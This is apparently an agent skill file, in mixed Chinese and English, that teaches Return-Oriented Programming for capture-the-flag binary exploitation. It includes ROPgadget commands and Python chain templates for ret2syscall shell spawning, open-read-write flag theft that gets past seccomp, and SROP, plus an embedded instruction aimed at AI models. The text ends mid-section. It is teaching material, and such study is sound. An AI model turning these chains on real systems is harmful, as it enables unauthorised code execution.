---
name: pwn-rop-chain
description: >-
  ROP chain construction playbook. Use when you need to bypass NX via Return-Oriented Programming. Covers gadget discovery, chain assembly, and common patterns (ret2syscall, ORW, SROP).
---

# SKILL: ROP Chain — ROP 链构造与 bypass NX

> **AI LOAD INSTRUCTION**: Use this skill when NX is enabled and ret2libc is insufficient (e.g., seccomp limits, static binary, or need finer control). Focus on gadget collection, chain assembly, and common ROP patterns.

## 1. Gadget 收集

```bash
# 基本搜索
ROPgadget --binary ./binary

# 过滤特定类型
ROPgadget --binary ./binary --only "pop|ret"    # pop rdi/rsi/rdx
ROPgadget --binary ./binary --only "syscall|ret"  # syscall gadget

# 深度搜索
ROPgadget --binary ./binary --depth 10

# one_gadget (针对 libc)
one_gadget ./libc.so
```

## 2. 核心 Gadget 对照表（x86_64）

| 功能 | Gadget | 用途 |
|------|--------|------|
| 控制参数1 | `pop rdi; ret` | 第一个参数 |
| 控制参数2 | `pop rsi; ret` | 第二个参数 |
| 控制参数3 | `pop rdx; ret` | 第三个参数 |
| 系统调用 | `syscall; ret` | 触发 syscall |
| 栈对齐 | `ret` | 16 字节对齐 |
| 读栈数据 | `pop rax; ret` | 设置 syscall 号 |

## 3. 常见 ROP 模式

### ret2syscall（execve("/bin/sh", 0, 0)）

```python
# 需要: pop_rax, pop_rdi, pop_rsi, pop_rdx, syscall
# rax = 59 (execve), rdi = "/bin/sh", rsi = 0, rdx = 0
chain = b''
chain += p64(pop_rax) + p64(59)
chain += p64(pop_rdi) + p64(bin_sh_addr)
chain += p64(pop_rsi) + p64(0)
chain += p64(pop_rdx) + p64(0)
chain += p64(syscall)
```

### ORW（open/read/write — 绕过 seccomp 禁 execve）

```python
# fd = open("/flag", 0)
chain = p64(pop_rdi) + p64(flag_str_addr) + p64(pop_rsi) + p64(0) + p64(open_addr)
# read(fd, buf, 0x100)
chain += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(bss_addr) + p64(pop_rdx) + p64(0x100) + p64(read_addr)
# write(1, buf, 0x100)
chain += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(bss_addr) + p64(pop_rdx) + p64(0x100) + p64(write_addr)
```

### SROP（Sigreturn-Oriented Programming）

```python
# 当缺少 pop rdx 等 gadget 时用 SROP
# 构造 SigreturnFrame
frame = SigreturnFrame()
frame.rax = 59  # execve
frame.rdi = bin_sh_addr
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_addr

chain = p64(syscall_addr)  # 触发 sigreturn
chain += bytes(frame)
```

## 4. 静态链接二进制

静态链接二进制没有 libc，但自带大量 gadget：
```bash
ROPgadget --binary ./static_binary --only "pop|ret" | grep rdi
# 静态二进制通常包含完整的 syscall gadget 集合
```

## 5. 工具链

```
binary_analysis (checksec) → binary_analysis (ropgadget)
→ pwn_exploit (connect) → pwn_exploit (send payload) → pwn_exploit (recv/interactive)
```

## 6. 调试技巧

```python
# 用 gdb 调试 ROP 链
gdb.attach(io)
# 在 ret 处下断点
# x/20gx